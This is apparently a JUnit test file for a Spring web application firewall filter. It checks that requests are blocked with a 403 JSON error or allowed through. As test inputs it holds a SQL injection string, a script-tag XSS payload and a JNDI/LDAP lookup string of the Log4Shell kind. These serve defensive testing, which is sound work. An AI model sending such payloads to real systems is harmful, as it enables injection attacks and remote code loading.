package com.omni.scaffolding.security.waf;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.omni.scaffolding.config.OmniSecurityProperties;
import jakarta.servlet.ServletException;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.mock.web.MockFilterChain;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockHttpServletResponse;

import java.io.IOException;
import java.nio.charset.StandardCharsets;

import static org.assertj.core.api.Assertions.assertThat;

class AttackGuardFilterTest {

    private final ObjectMapper objectMapper = new ObjectMapper();
    private OmniSecurityProperties properties;
    private AttackGuardFilter filter;

    @BeforeEach
    void setUp() {
        properties = new OmniSecurityProperties();
        filter = new AttackGuardFilter(properties, new WafRuleEngine(), objectMapper);
    }

    @Test
    void blocksMaliciousQueryWith403Json() throws ServletException, IOException {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/api/system/users");
        request.setQueryString("id=1' union select 1,2--");
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(response.getStatus()).isEqualTo(403);
        assertThat(chain.getRequest()).isNull();
        JsonNode body = objectMapper.readTree(response.getContentAsByteArray());
        assertThat(body.path("message").asText()).isEqualTo("请求包含非法内容");
        assertThat(body.path("code").asInt()).isEqualTo(403);
    }

    @Test
    void allowsCleanRequest() throws ServletException, IOException {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/api/system/users");
        request.setQueryString("page=1&size=10");
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(response.getStatus()).isEqualTo(200);
        assertThat(chain.getRequest()).isSameAs(request);
    }

    @Test
    void skipsWhenDisabled() throws ServletException, IOException {
        properties.getWaf().setEnabled(false);
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/api/x");
        request.setQueryString("q=<script>alert(1)</script>");
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(chain.getRequest()).isSameAs(request);
        assertThat(response.getStatus()).isEqualTo(200);
    }

    @Test
    void skipsExcludedHealthPath() throws ServletException, IOException {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/actuator/health");
        request.setQueryString("q=<script>alert(1)</script>");
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(chain.getRequest()).isSameAs(request);
    }

    @Test
    void scansJsonBodyAndCachesForDownstream() throws ServletException, IOException {
        MockHttpServletRequest request = new MockHttpServletRequest("POST", "/api/system/notices");
        request.setContentType("application/json");
        byte[] payload = "{\"content\":\"hello\"}".getBytes(StandardCharsets.UTF_8);
        request.setContent(payload);
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(response.getStatus()).isEqualTo(200);
        assertThat(chain.getRequest()).isInstanceOf(CachedBodyHttpServletRequest.class);
        assertThat(chain.getRequest().getInputStream().readAllBytes()).isEqualTo(payload);
    }

    @Test
    void blocksMaliciousJsonBody() throws ServletException, IOException {
        MockHttpServletRequest request = new MockHttpServletRequest("POST", "/api/system/notices");
        request.setContentType("application/json");
        request.setContent("{\"content\":\"${jndi:ldap://x/a}\"}".getBytes(StandardCharsets.UTF_8));
        MockHttpServletResponse response = new MockHttpServletResponse();
        MockFilterChain chain = new MockFilterChain();

        filter.doFilter(request, response, chain);

        assertThat(response.getStatus()).isEqualTo(403);
        assertThat(chain.getRequest()).isNull();
    }
}
